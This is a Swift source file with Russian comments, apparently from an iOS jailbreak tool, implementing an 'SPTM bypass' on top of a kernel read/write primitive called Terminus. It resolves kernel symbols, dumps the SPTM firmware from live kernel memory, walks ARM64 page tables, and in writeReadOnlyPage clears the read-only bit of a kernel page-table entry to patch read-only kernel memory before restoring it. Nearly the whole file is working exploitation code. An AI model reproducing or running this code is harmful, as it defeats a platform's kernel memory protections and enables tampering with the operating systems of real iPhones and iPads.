/// 3. `writeReadOnlyPage(address:data:)` — сам обход: снимает у leaf-PTE бит
///    AP[2] (read-only) с проверкой обратным чтением, пишет данные Terminus,
///    подтверждает запись и возвращает PTE в исходное значение. Пока страница
///    writable для EL1, запись проходит без Data Abort, а после возврата PTE
///    защита SPTM снова действует.
///
/// Ни один адрес и ни одно смещение не зашиты под конкретную модель: символы
/// читаются из таблицы символов работающего ядра, таблицы страниц — из его же
/// структур, поэтому модуль одинаков для iPhone и iPad.
enum SPTMBypass {
    // MARK: Формат и пределы

    private static let pageSize: UInt64 = 0x4000
    private static let pageMask: UInt64 = 0x3FFF
    private static let machMagic64: UInt32 = 0xFEEDFACF
    private static let maxFirmwareSize: UInt64 = 32 * 1024 * 1024
    private static let maxLoadCommands: UInt32 = 8192
    private static let maxLoadCommandsSize: UInt32 = 0x80000
    private static let maxSymbolStringBytes: UInt32 = 16 * 1024 * 1024
    private static let maxSymbolCount: UInt32 = 2_000_000
    private static let readChunk = 256 * 1024
    private static let firmwareFileName = "sptm.runtime.release"
    /// Биты прав в PTE XNU/arm64e: AP[2] (0x80) — read-only, AP[1] (0x40),
    /// плюс аппаратные биты 53/54 (0x0060000000000000).
    private static let readOnlyBit: UInt64 = 0x80
    private static let tablePhysicalMask: UInt64 = 0x0000_FFFF_FFFF_C000

    // MARK: Отчёты

    struct FirmwareReport {
        let success: Bool
        let message: String
        let path: String?
        let liveBase: UInt64
        let staticBase: UInt64
        let slide: Int64
        let size: Int
    }

    struct TranslationReport {
        let success: Bool
        let message: String
        let physical: UInt64
        let leafAddress: UInt64
        let entry: UInt64
        let permission: UInt8
        let writable: Bool
        let blockMapping: Bool
    }

    struct WriteReport {
        let success: Bool
        let message: String
        let leafAddress: UInt64
        let originalEntry: UInt64
        let patchedEntry: UInt64
        let restored: Bool
    }

    // MARK: Точка входа в конце инициализации Terminus

    /// Вызывается один раз в конце успешного krw_init (после self-test).
    /// Только читает ядро: извлекает прошивку SPTM и печатает сводку по
    /// таблицам страниц. Ничего не пишет в ядро, поэтому не может навредить
    /// сессии; все строки уходят в общий журнал.
    static func runAfterKernelReady(log: @escaping (String) -> Void) {
        guard RPJKrwIsReady() else {
            log("[SPTM] сессия Terminus не активна — модуль SPTM пропущен")
            return
        }
        guard let layout = loadKernelLayout(kernelBase: RPJKrwKernelBase(), slide: RPJKrwKernelSlide()) else {
            log("[SPTM] заголовок Mach-O ядра не прочитан — модуль SPTM пропущен")
            return
        }
        let names = ["sptm_args", "ptov_table", "kernel_pmap", "cpu_ttep", "gPhysBase", "gVirtBase", "gPhysSize"]
        let symbols = findSymbols(names, in: layout)
        log("[SPTM] \(extractRuntimeFirmware(layout: layout, symbols: symbols).message)")
        log("[SPTM] \(pageTableSummary(layout: layout, symbols: symbols))")
    }

    /// Публичная точка входа «добыть SPTM»: извлекает образ прошивки SPTM из
    /// памяти ядра и сохраняет его в Documents/RecPlayLogs/sptm.runtime.release.
    static func extractRuntimeFirmware() -> FirmwareReport {
        guard RPJKrwIsReady() else {
            return failureReport("извлечение SPTM: сессия Terminus не активна")
        }
        guard let layout = loadKernelLayout(kernelBase: RPJKrwKernelBase(), slide: RPJKrwKernelSlide()) else {
            return failureReport("извлечение SPTM: заголовок Mach-O ядра или его таблица символов недоступны")
        }
        let symbols = findSymbols(["sptm_args"], in: layout)
        return extractRuntimeFirmware(layout: layout, symbols: symbols)
    }

    // MARK: 1. Извлечение прошивки SPTM

    private struct FirmwareImage {
        let data: Data
        let staticBase: UInt64
        let slide: Int64
        let segmentCount: Int
    }

    private static func failureReport(_ message: String) -> FirmwareReport {
        return FirmwareReport(success: false, message: message, path: nil,
                              liveBase: 0, staticBase: 0, slide: 0, size: 0)
    }

    private static func extractRuntimeFirmware(layout: KernelLayout,
                                               symbols: [String: UInt64]) -> FirmwareReport {
        let kernelBase = layout.kernelBase
        let slide = layout.slide
        guard let sptmArgs = symbols["sptm_args"] else {
            return failureReport("извлечение SPTM: символ sptm_args не найден (ядро без SPTM или таблица символов урезана)")
        }
        let argsAddress = slide &+ sptmArgs
        guard let arguments = readKernelU64(argsAddress),
              isKernelAddress(arguments, kernelBase: kernelBase) else {
            return failureReport(String(format: "извлечение SPTM: sptm_args=0x%llx не прочитан", argsAddress))
        }
        // Путь Relaxin: sptm_args -> +0x60 отладочный заголовок -> +0x10 SPTM,
        // +0x20 TXM (TXM нужен только для журнала).
        guard let debugHeader = readKernelU64(arguments + 0x60),
              isKernelAddress(debugHeader, kernelBase: kernelBase) else {
            return failureReport(String(format: "извлечение SPTM: отладочный заголовок не прочитан (sptm_args=0x%llx)", arguments))
        }
        guard let sptmBase = readKernelU64(debugHeader + 0x10),
              isKernelAddress(sptmBase, kernelBase: kernelBase),
              (sptmBase & pageMask) == 0 else {
            return failureReport(String(format: "извлечение SPTM: живой адрес SPTM не найден (debug header=0x%llx)", debugHeader))
        }
        let txmBase = readKernelU64(debugHeader + 0x20) ?? 0
        guard let image = readFirmwareImage(liveBase: sptmBase, kernelBase: kernelBase) else {
            return failureReport(String(format: "извлечение SPTM: по адресу 0x%llx нет корректного Mach-O SPTM", sptmBase))
        }
        guard let url = firmwareFileURL() else {
            return failureReport("извлечение SPTM: каталог Documents/RecPlayLogs недоступен")
        }
        do {
            try image.data.write(to: url, options: .atomic)
        } catch {
            return failureReport("извлечение SPTM: не удалось сохранить файл: \(error.localizedDescription)")
        }
        let message = String(format:
            "SPTM извлечён: live=0x%llx static=0x%llx slide=%+lld размер=%d байт сегментов=%d TXM=0x%llx файл=%@",
            sptmBase, image.staticBase, image.slide, image.data.count,
            image.segmentCount, txmBase, url.path)
        return FirmwareReport(success: true, message: message, path: url.path,
                              liveBase: sptmBase, staticBase: image.staticBase,
                              slide: image.slide, size: image.data.count)
    }

    /// Читает Mach-O SPTM из памяти ядра: заголовок, LC_SEGMENT_64, затем все
    /// сегменты по их файловым смещениям (тот же порядок проверок, что в
    /// Relaxin, с поправкой на отрицательный slide: на A13 iOS 27 SPTM
    /// загружен ниже статической базы Mach-O).
    private static func readFirmwareImage(liveBase: UInt64, kernelBase: UInt64) -> FirmwareImage? {
        guard let header = readKernelBytes(liveBase, 32),
              le32(header, 0) == machMagic64,
              let ncmds = le32(header, 16),
              let sizeofcmds = le32(header, 20),
              ncmds > 0, ncmds < maxLoadCommands,
              sizeofcmds >= 8, sizeofcmds <= maxLoadCommandsSize,
              liveBase <= UInt64.max - 32 - UInt64(sizeofcmds),
              let commands = readKernelBytes(liveBase + 32, Int(sizeofcmds)) else {
            return nil
        }
        var segments: [(vmaddr: UInt64, fileoff: UInt64, filesize: UInt64)] = []
        var cursor = 0
        var staticBase: UInt64 = 0
        var fileSize: UInt64 = 0
        for _ in 0..<ncmds {
            guard cursor + 8 <= commands.count,
                  let cmd = le32(commands, cursor),
                  let cmdsize = le32(commands, cursor + 4),
                  cmdsize >= 8, cursor + Int(cmdsize) <= commands.count else {
                return nil
            }
            let size = Int(cmdsize)
            if cmd == 0x19, size >= 72 { // LC_SEGMENT_64
                let nameBytes = commands.subdata(in: cursor + 8..<cursor + 24)
                let name = String(decoding: nameBytes.prefix { $0 != 0 }, as: UTF8.self)
                let vmaddr = le64(commands, cursor + 24) ?? 0
                let fileoff = le64(commands, cursor + 40) ?? 0
                let filesize = le64(commands, cursor + 48) ?? 0
                if fileoff == 0 && name == "__TEXT" { staticBase = vmaddr }
                if filesize > UInt64.max - fileoff { return nil }
                let end = fileoff + filesize
                if end > fileSize { fileSize = end }
                segments.append((vmaddr: vmaddr, fileoff: fileoff, filesize: filesize))
            }
            cursor += size
        }
        guard cursor == commands.count, staticBase != 0,
              fileSize > 0, fileSize <= maxFirmwareSize else {
            return nil
        }
        let slideBits = liveBase &- staticBase
        let slide = Int64(bitPattern: slideBits)
        guard (slideBits & pageMask) == 0, slide >= -0x200_000_000, slide <= 0x200_000_000 else {
            return nil
        }
        var image = Data(count: Int(fileSize))
        var segmentCount = 0
        for segment in segments where segment.filesize > 0 {
            let runtime = segment.vmaddr &+ slideBits
            guard isKernelAddress(runtime, kernelBase: kernelBase) else { return nil }
            var copied: UInt64 = 0
            while copied < segment.filesize {
                let amount = Int(min(UInt64(readChunk), segment.filesize - copied))
                guard let chunk = readKernelBytes(runtime + copied, amount) else { return nil }
                let start = Int(segment.fileoff + copied)
                guard start >= 0, start + amount <= image.count else { return nil }
                image.replaceSubrange(start..<(start + amount), with: chunk)
                copied += UInt64(amount)
            }
            segmentCount += 1
        }
        return FirmwareImage(data: image, staticBase: staticBase, slide: slide, segmentCount: segmentCount)
    }

    private static func firmwareFileURL() -> URL? {
        guard let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first else {
            return nil
        }
        let dir = docs.appendingPathComponent("RecPlayLogs", isDirectory: true)
        do {
            try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        } catch {
            return nil
        }
        return dir.appendingPathComponent(firmwareFileName)
    }

    // MARK: 2. Символы и таблицы страниц

    private struct Segment {
        let name: String
        let vmaddr: UInt64
        let fileoff: UInt64
        let filesize: UInt64
    }

    private struct KernelLayout {
        let kernelBase: UInt64
        let slide: UInt64
        let textVMAddr: UInt64
        let segments: [Segment]
        let symoff: UInt32
        let nsyms: UInt32
        let stroff: UInt32
        let strsize: UInt32

        var hasSymbols: Bool { nsyms > 0 && strsize > 0 }

        func runtimeAddress(forFileOffset offset: UInt64) -> UInt64? {
            for segment in segments where segment.filesize > 0 {
                if offset >= segment.fileoff, offset < segment.fileoff + segment.filesize {
                    let runtimeSegment = kernelBase &+ (segment.vmaddr &- textVMAddr)
                    return runtimeSegment &+ (offset &- segment.fileoff)
                }
            }
            return nil
        }
    }

    private static func loadKernelLayout(kernelBase: UInt64, slide: UInt64) -> KernelLayout? {
        guard kernelBase != 0,
              let header = readKernelBytes(kernelBase, 32),
              le32(header, 0) == machMagic64,
              let ncmds = le32(header, 16),
              let sizeofcmds = le32(header, 20),
              ncmds > 0, ncmds < maxLoadCommands,
              sizeofcmds >= 8, sizeofcmds <= maxLoadCommandsSize,
              kernelBase <= UInt64.max - 32 - UInt64(sizeofcmds),
              let commands = readKernelBytes(kernelBase + 32, Int(sizeofcmds)) else {
            return nil
        }
        var segments: [Segment] = []
        var symoff: UInt32 = 0
        var nsyms: UInt32 = 0
        var stroff: UInt32 = 0
        var strsize: UInt32 = 0
        var offset = 0
        for _ in 0..<ncmds {
            guard offset + 8 <= commands.count,
                  let cmd = le32(commands, offset),
                  let cmdsize = le32(commands, offset + 4),
                  cmdsize >= 8, offset + Int(cmdsize) <= commands.count else { break }
            let size = Int(cmdsize)
            if cmd == 0x19, size >= 72 { // LC_SEGMENT_64
                let nameBytes = commands.subdata(in: offset + 8..<offset + 24)
                let name = String(decoding: nameBytes.prefix { $0 != 0 }, as: UTF8.self)
                let vmaddr = le64(commands, offset + 24) ?? 0
                let fileoff = le64(commands, offset + 40) ?? 0
                let filesize = le64(commands, offset + 48) ?? 0
                segments.append(Segment(name: name, vmaddr: vmaddr, fileoff: fileoff, filesize: filesize))
            } else if cmd == 0x2, size >= 24 { // LC_SYMTAB
                symoff = le32(commands, offset + 8) ?? 0
                nsyms = le32(commands, offset + 12) ?? 0
                stroff = le32(commands, offset + 16) ?? 0
                strsize = le32(commands, offset + 20) ?? 0
            }
            offset += size
        }
        let textSegment: Segment? = segments.first(where: { $0.name == "__TEXT" && $0.fileoff == 0 }) ?? segments.first(where: { $0.name == "__TEXT" }) ?? segments.first
        guard let text = textSegment else {
            return nil
        }
        return KernelLayout(kernelBase: kernelBase, slide: slide, textVMAddr: text.vmaddr,
                            segments: segments, symoff: symoff, nsyms: nsyms,
                            stroff: stroff, strsize: strsize)
    }

    /// Ищет символы ядра по точным именам (как с ведущим «_», так и без него)
    /// в LC_SYMTAB главного образа ядра. Возвращает несдвинутые адреса n_value.
    private static func findSymbols(_ names: [String], in layout: KernelLayout) -> [String: UInt64] {
        guard layout.hasSymbols, layout.nsyms <= maxSymbolCount,
              layout.strsize > 0, layout.strsize <= 64 * 1024 * 1024,
              let strAddress = layout.runtimeAddress(forFileOffset: UInt64(layout.stroff)) else {
            return [:]
        }
        var wanted: [String: String] = [:]
        for name in names {
            wanted[name] = name
            wanted["_" + name] = name
        }
        var offsets: [UInt32: String] = [:]
        let limit = min(layout.strsize, maxSymbolStringBytes)
        var consumed: UInt32 = 0
        var carry = Data()
        var carryStart: UInt32 = 0
        while consumed < limit, offsets.count < 64 {
            let amount = Int(min(UInt32(readChunk), limit - consumed))
            guard let chunk = readKernelBytes(strAddress + UInt64(consumed), amount) else { break }
            let bytes = [UInt8](carry) + [UInt8](chunk)
            var nameStart = 0
            var cursor = 0
            while cursor < bytes.count {
                if bytes[cursor] == 0 {
                    if cursor > nameStart, cursor - nameStart <= 96 {
                        let candidate = String(decoding: bytes[nameStart..<cursor], as: UTF8.self)
                        if let wantedName = wanted[candidate] {
                            offsets[carryStart + UInt32(nameStart)] = wantedName
                        }
                    }
                    nameStart = cursor + 1
                }
                cursor += 1
            }
            if nameStart < bytes.count {
                carry = Data(bytes[nameStart..<bytes.count])
                carryStart = carryStart + UInt32(nameStart)
            } else {
                carry = Data()
                carryStart = carryStart + UInt32(bytes.count)
            }
            consumed += UInt32(amount)
        }
        guard !offsets.isEmpty else { return [:] }
        var result: [String: UInt64] = [:]
        var symbolIndex: UInt32 = 0
        let batchSize: UInt32 = 2048
        while symbolIndex < layout.nsyms, result.count < names.count {
            let batch = min(batchSize, layout.nsyms - symbolIndex)
            let fileOffset = UInt64(layout.symoff) + UInt64(symbolIndex) * 16
            guard let address = layout.runtimeAddress(forFileOffset: fileOffset),
                  let chunk = readKernelBytes(address, Int(batch) * 16) else { break }
            for index in 0..<Int(batch) {
                let base = index * 16
                guard let strx = le32(chunk, base),
                      let wantedName = offsets[strx],
                      result[wantedName] == nil,
                      let value = le64(chunk, base + 8), value != 0 else { continue }
                result[wantedName] = value
            }
            symbolIndex += batch
        }
        return result
    }

    private struct PhysicalRange {
        let physical: UInt64
        let virtual: UInt64
        let length: UInt64
    }

    private struct PageTableState {
        let kernelBase: UInt64
        let slide: UInt64
        let layout: KernelLayout
        let ranges: [PhysicalRange]
        let rootTable: UInt64
        let rootPhysical: UInt64
    }

    private static func loadPageTableState(layout: KernelLayout,
                                           symbols: [String: UInt64]) -> (state: PageTableState?, reason: String) {
        let kernelBase = layout.kernelBase
        let slide = layout.slide
        // Физико-виртуальные диапазоны: SPTM-формат ptov_table (указатель на
        // счётчик и указатель на таблицу, длина в 16-КиБ страницах) либо,
        // как резерв, gVirtBase/gPhysBase/gPhysSize ядра.
        var ranges: [PhysicalRange] = []
        if let ptovTable = symbols["ptov_table"] {
            let slot = slide &+ ptovTable
            if let countKva = readKernelU64(slot), isKernelAddress(countKva, kernelBase: kernelBase),
               let tableKva = readKernelU64(slot + 8), isKernelAddress(tableKva, kernelBase: kernelBase),
               let count = readKernelU32(countKva), count > 0, count <= 32,
               let raw = readKernelBytes(tableKva, Int(count) * 24) {
                for index in 0..<Int(count) {
                    let base = index * 24
                    guard let pa = le64(raw, base), let va = le64(raw, base + 8),
                          let lenPages = le64(raw, base + 16),
                          lenPages > 0, lenPages <= UInt64.max >> 14 else {
                        ranges = []
                        break
                    }
                    let length = lenPages << 14
                    guard length > 0, pa <= UInt64.max - length else {
                        ranges = []
                        break
                    }
                    ranges.append(PhysicalRange(physical: pa, virtual: va, length: length))
                }
            }
        }
        if ranges.isEmpty,
           let physBaseSymbol = symbols["gPhysBase"], let virtBaseSymbol = symbols["gVirtBase"],
           let physSizeSymbol = symbols["gPhysSize"],
           let physBase = readKernelU64(slide &+ physBaseSymbol),
           let virtBase = readKernelU64(slide &+ virtBaseSymbol),
           let physSize = readKernelU64(slide &+ physSizeSymbol),
           physBase != 0, virtBase != 0, physSize > 0, physBase <= UInt64.max - physSize {
            ranges.append(PhysicalRange(physical: physBase, virtual: virtBase, length: physSize))
        }
        // Корень таблиц ядра: pmap->tte (KVA) и pmap->ttep (PA) из kernel_pmap,
        // при отсутствии символа — cpu_ttep (PA корневой таблицы).
        var rootTable: UInt64 = 0
        var rootPhysical: UInt64 = 0
        if let kernelPmapSymbol = symbols["kernel_pmap"],
           let rawPmap = readKernelU64(slide &+ kernelPmapSymbol) {
            let pmap = canonicalPointer(rawPmap, kernelBase: kernelBase)
            if isKernelAddress(pmap, kernelBase: kernelBase) {
                rootTable = readKernelU64(pmap) ?? 0
                rootPhysical = readKernelU64(pmap + 8) ?? 0
            }
        }
        if rootPhysical == 0, let cpuTtepSymbol = symbols["cpu_ttep"],
           let raw = readKernelU64(slide &+ cpuTtepSymbol) {
            rootPhysical = raw & 0x0000_FFFF_FFFF_FFFC
        }
        if !isKernelAddress(rootTable, kernelBase: kernelBase) { rootTable = 0 }
        if rootPhysical != 0 { rootPhysical &= ~pageMask }
        guard rootTable != 0 || rootPhysical != 0 else {
            return (nil, "корневая таблица ядра не найдена (kernel_pmap/cpu_ttep)")
        }
        guard !ranges.isEmpty else {
            return (nil, "таблица ptov_table недоступна — физические адреса таблиц не перевести в виртуальные")
        }
        let state = PageTableState(kernelBase: kernelBase, slide: slide, layout: layout,
                                   ranges: ranges, rootTable: rootTable, rootPhysical: rootPhysical)
        return (state, "")
    }

    private static func virtualAddress(forPhysical physical: UInt64, in state: PageTableState) -> UInt64? {
        for range in state.ranges {
            if physical >= range.physical, physical - range.physical < range.length {
                return range.virtual &+ (physical - range.physical)
            }
        }
        return nil
    }

    private struct TranslationLevel {
        let indexMask: UInt64
        let shift: UInt64
        let offsetMask: UInt64
    }

    /// Геометрия 16-КиБ таблиц ARM64 (XNU arm64 pmap: 1 + 3 + 11 + 11 бит
    /// индексов и 14 бит смещения страницы).
    private static let translationLevels: [TranslationLevel] = [
        TranslationLevel(indexMask: 0x0000_8000_0000_0000, shift: 47, offsetMask: 0x0000_7FFF_FFFF_FFFF),
        TranslationLevel(indexMask: 0x0000_0070_0000_0000, shift: 36, offsetMask: 0x0000_000F_FFFF_FFFF),
        TranslationLevel(indexMask: 0x0000_000F_FE00_0000, shift: 25, offsetMask: 0x0000_0000_01FF_FFFF),
        TranslationLevel(indexMask: 0x0000_0000_01FF_C000, shift: 14, offsetMask: 0x0000_0000_0000_3FFF),
    ]

    /// Транслирует виртуальный адрес ядра в физический по таблицам страниц
    /// SPTM и возвращает leaf-PTE (его адрес, значение и права).
    static func translate(address: UInt64) -> TranslationReport {
        guard RPJKrwIsReady() else { return translationFailure("трансляция: сессия Terminus не активна") }
        guard let layout = loadKernelLayout(kernelBase: RPJKrwKernelBase(), slide: RPJKrwKernelSlide()) else {
            return translationFailure("трансляция: заголовок ядра не прочитан")
        }
        let names = ["ptov_table", "kernel_pmap", "cpu_ttep", "gPhysBase", "gVirtBase", "gPhysSize"]
        let symbols = findSymbols(names, in: layout)
        let loaded = loadPageTableState(layout: layout, symbols: symbols)
        guard let state = loaded.state else { return translationFailure("трансляция: \(loaded.reason)") }
        return translate(address: address, state: state)
    }

    private static func translationFailure(_ message: String) -> TranslationReport {
        return TranslationReport(success: false, message: message, physical: 0, leafAddress: 0,
                                 entry: 0, permission: 0, writable: false, blockMapping: false)
    }

    private static func translate(address: UInt64, state: PageTableState) -> TranslationReport {
        guard isKernelAddress(address, kernelBase: state.kernelBase) else {
            return translationFailure(String(format: "трансляция: 0x%llx не адрес ядра", address))
        }
        var table: UInt64 = 0
        if state.rootTable != 0 {
            table = state.rootTable
        } else if let mapped = virtualAddress(forPhysical: state.rootPhysical, in: state) {
            table = mapped
        }
        guard table != 0 else {
            return translationFailure("трансляция: корневая таблица не переведена в виртуальный адрес")
        }
        for level in 0..<translationLevels.count {
            let geometry = translationLevels[level]
            let index = (address & geometry.indexMask) >> geometry.shift
            let entryAddress = table &+ index * 8
            guard let entry = readKernelU64(entryAddress) else {
                return translationFailure(String(format: "трансляция: PTE уровня %d (0x%llx) не прочитан", Int32(level), entryAddress))
            }
            guard (entry & 0x1) != 0 else {
                return translationFailure(String(format: "трансляция: запись уровня %d (0x%llx) недействительна", Int32(level), entryAddress))
            }
            let isBlock = (entry & 0x2) == 0
            if level < translationLevels.count - 1 && !isBlock {
                let nextPhysical = entry & tablePhysicalMask
                guard let nextTable = virtualAddress(forPhysical: nextPhysical, in: state) else {
                    return translationFailure(String(format: "трансляция: таблица уровня %d pa=0x%llx вне ptov_table", Int32(level + 1), nextPhysical))
                }
                table = nextTable
                continue
            }
            if level == translationLevels.count - 1 && isBlock {
                return translationFailure(String(format: "трансляция: PTE уровня 3 (0x%llx) имеет тип блока", entryAddress))
            }
            let levelOffsetMask = level == translationLevels.count - 1 ? pageMask : geometry.offsetMask
            let physical = (entry & tablePhysicalMask & ~levelOffsetMask) | (address & levelOffsetMask)
            let permission = permissionBits(of: entry)
            let writable = (entry & readOnlyBit) == 0
            let kind = isBlock ? "блок L\(level)" : "страница L3"
            let message = String(format:
                "VA 0x%llx → PA 0x%llx, PTE@0x%llx = 0x%016llx (%@), perm=0x%x, %@",
                address, physical, entryAddress, entry, kind, UInt32(permission), writable ? "writable" : "read-only")
            return TranslationReport(success: true, message: message, physical: physical,
                                     leafAddress: entryAddress, entry: entry,
                                     permission: permission, writable: writable,
                                     blockMapping: isBlock)
        }
        return translationFailure("трансляция: лист не найден")
    }

    /// 4-битная модель прав XNU/arm64e: биты 7:6 PTE (AP) и биты 53/54.
    private static func permissionBits(of entry: UInt64) -> UInt8 {
        let ap = UInt8((entry >> 4) & 0xC)
        let high = UInt8(((entry >> 52) & 2) | ((entry >> 54) & 1))
        return ap | high
    }

    /// Неразрушающая сводка: находит read-only сегмент ядра (__TEXT_EXEC или
    /// __TEXT), показывает его PTE и права. Ничего не пишет в память.
    private static func pageTableSummary(layout: KernelLayout, symbols: [String: UInt64]) -> String {
        let loaded = loadPageTableState(layout: layout, symbols: symbols)
        guard let state = loaded.state else { return "таблицы страниц: \(loaded.reason)" }
        let textSegment: Segment? = layout.segments.first(where: { $0.name == "__TEXT_EXEC" }) ?? layout.segments.first(where: { $0.name == "__TEXT" })
        guard let segment = textSegment else {
            return "таблицы страниц: сегменты ядра не найдены"
        }
        let runtime = layout.kernelBase &+ (segment.vmaddr &- layout.textVMAddr)
        let report = translate(address: runtime, state: state)
        if report.success {
            return "таблицы страниц: \(segment.name) \(report.message)"
        }
        return "таблицы страниц: \(report.message)"
    }

    // MARK: 3. Обход: запись в read-only страницу ядра

    /// Записывает data по адресу ядра address, даже если страница отображена
    /// только для чтения (SPTM / AP[2]).
    ///
    /// Шаги: найти leaf-PTE → снять бит AP[2] (read-only) → убедиться обратным
    /// чтением, что PTE изменился → выполнить запись Terminus → проверить
    /// прочитанное → вернуть PTE в исходное значение и проверить восстановление.
    /// При несостыковке PTE восстанавливается, а результат честно сообщает
    /// причину. Диапазон должен лежать внутри одной 16-КиБ страницы.
    ///
    /// Важно: если SPTM держит страницу только для чтения и на своём уровне
    /// (а не только битом AP[2] PTE), неудачная запись может дать Data Abort —
    /// поэтому функция вызывается явно, а не автоматически при старте ядра.
    static func writeReadOnlyPage(address: UInt64, data: Data) -> WriteReport {
        let fail = { (message: String) -> WriteReport in
            WriteReport(success: false, message: message, leafAddress: 0,
                        originalEntry: 0, patchedEntry: 0, restored: true)
        }
        guard RPJKrwIsReady() else { return fail("запись SPTM: сессия Terminus не активна") }
        guard !data.isEmpty else { return fail("запись SPTM: пустые данные") }
        let pageOffset = Int(address & pageMask)
        guard pageOffset + data.count <= Int(pageSize) else {
            return fail("запись SPTM: диапазон пересекает границу 16-КиБ страницы")
        }
        guard let layout = loadKernelLayout(kernelBase: RPJKrwKernelBase(), slide: RPJKrwKernelSlide()) else {
            return fail("запись SPTM: заголовок ядра не прочитан")
        }
        let names = ["ptov_table", "kernel_pmap", "cpu_ttep", "gPhysBase", "gVirtBase", "gPhysSize"]
        let symbols = findSymbols(names, in: layout)
        let loaded = loadPageTableState(layout: layout, symbols: symbols)
        guard let state = loaded.state else { return fail("запись SPTM: \(loaded.reason)") }
        let target = translate(address: address, state: state)
        guard target.success else { return fail("запись SPTM: \(target.message)") }
        guard !target.blockMapping else {
            return fail("запись SPTM: страница отображена блоком — правка leaf-PTE не поддерживается")
        }
        let original = target.entry
        if target.writable {
            // Страница уже записываема: обход не нужен, пишем напрямую.
            guard writeKernelBytes(address, data),
                  let observed = readKernelBytes(address, data.count),
                  observed == data else {
                return fail("запись SPTM: прямая запись в записываемую страницу не подтвердилась")
            }
            return WriteReport(success: true, message: "запись выполнена без обхода: PTE уже writable",
                               leafAddress: target.leafAddress, originalEntry: original,
                               patchedEntry: original, restored: true)
        }
        // Снимаем только бит AP[2] (read-only); остальные права не трогаем.
        let patched = original & ~readOnlyBit
        guard patched != original else {
            return fail("запись SPTM: у PTE нет бита read-only, но страница помечена read-only")
        }
        guard writeKernelBytes(target.leafAddress, dataU64(patched)),
              let observedPatch = readKernelU64(target.leafAddress),
              observedPatch == patched else {
            let restored = restorePageTableEntry(address: target.leafAddress, entry: original)
            return fail("запись SPTM: PTE не переведён в writable (восстановление: \(restored ? "ok" : "не подтверждено"))")
        }
        let writeOK = writeKernelBytes(address, data)
        let observed = readKernelBytes(address, data.count)
        let restoreOK = restorePageTableEntry(address: target.leafAddress, entry: original)
        guard writeOK, observed == data else {
            return WriteReport(success: false,
                               message: "запись SPTM: запись не подтвердилась обратным чтением (PTE восстановлен: \(restoreOK ? "да" : "нет"))",
                               leafAddress: target.leafAddress, originalEntry: original,
                               patchedEntry: patched, restored: restoreOK)
        }
        guard restoreOK else {
            return WriteReport(success: false,
                               message: "запись SPTM: данные записаны, но PTE не вернулся к read-only — проверьте состояние ядра",
                               leafAddress: target.leafAddress, originalEntry: original,
                               patchedEntry: patched, restored: false)
        }
        let message = String(format:
            "SPTM обход сработал: PTE@0x%llx 0x%016llx → 0x%016llx, запись %d байт подтверждена, PTE восстановлен",
            target.leafAddress, original, patched, data.count)
        return WriteReport(success: true, message: message, leafAddress: target.leafAddress,
                           originalEntry: original, patchedEntry: patched, restored: true)
    }

    private static func restorePageTableEntry(address: UInt64, entry: UInt64) -> Bool {
        guard writeKernelBytes(address, dataU64(entry)) else { return false }
        return readKernelU64(address) == entry
    }

    // MARK: Чтение и запись памяти ядра через Terminus

    private static func readKernelBytes(_ address: UInt64, _ size: Int) -> Data? {
        guard address != 0, size > 0 else { return nil }
        var data = Data(count: size)
        let status: Int32 = data.withUnsafeMutableBytes { raw in
            guard let base = raw.bindMemory(to: UInt8.self).baseAddress else { return Int32(-2) }
            return RPJKrwKread(address, base, size)
        }
        return status == RPJKrwStatusOKValue() ? data : nil
    }

    private static func writeKernelBytes(_ address: UInt64, _ data: Data) -> Bool {
        guard address != 0, !data.isEmpty else { return false }
        let status: Int32 = data.withUnsafeBytes { raw in
            guard let base = raw.bindMemory(to: UInt8.self).baseAddress else { return Int32(-2) }
            return RPJKrwKwrite(address, base, data.count)
        }
        return status == RPJKrwStatusOKValue()
    }

    private static func readKernelU64(_ address: UInt64) -> UInt64? {
        guard let data = readKernelBytes(address, 8) else { return nil }
        return le64(data, 0)
    }

    private static func readKernelU32(_ address: UInt64) -> UInt32? {
        guard let data = readKernelBytes(address, 4) else { return nil }
        return le32(data, 0)
    }

    private static func dataU64(_ value: UInt64) -> Data {
        var little = value.littleEndian
        return withUnsafeBytes(of: &little) { Data($0) }
    }

    private static func le32(_ data: Data, _ offset: Int) -> UInt32? {
        guard offset >= 0, offset + 4 <= data.count else { return nil }
        return data.withUnsafeBytes { raw -> UInt32 in
            raw.loadUnaligned(fromByteOffset: offset, as: UInt32.self).littleEndian
        }
    }

    private static func le64(_ data: Data, _ offset: Int) -> UInt64? {
        guard offset >= 0, offset + 8 <= data.count else { return nil }
        return data.withUnsafeBytes { raw -> UInt64 in
            raw.loadUnaligned(fromByteOffset: offset, as: UInt64.self).littleEndian
        }
    }

    // MARK: Адреса ядра (39/42-битные, со снятием PAC-меток)

    private static func pointerBits(kernelBase: UInt64) -> UInt32 {
        return (kernelBase >> 40) == 0xffffff ? 39 : 42
    }

    private static func canonicalPointer(_ raw: UInt64, kernelBase: UInt64) -> UInt64 {
        guard raw != 0, kernelBase != 0 else { return 0 }
        let bits = pointerBits(kernelBase: kernelBase)
        let mask = (UInt64(1) << bits) - 1
        var value = raw & mask
        if value & (UInt64(1) << (bits - 1)) != 0 {
            value |= ~mask
        }
        return value
    }

    private static func isKernelAddress(_ raw: UInt64, kernelBase: UInt64) -> Bool {
        guard raw != 0, kernelBase != 0 else { return false }
        let canonical = canonicalPointer(raw, kernelBase: kernelBase)
        if pointerBits(kernelBase: kernelBase) == 39 {
            return canonical >= 0xffffffdc00000000 && canonical <= 0xfffffffbffffffff
        }
        return canonical >= 0xfffffe0000000000 && canonical <= 0xfffffecfffffffff
    }
}
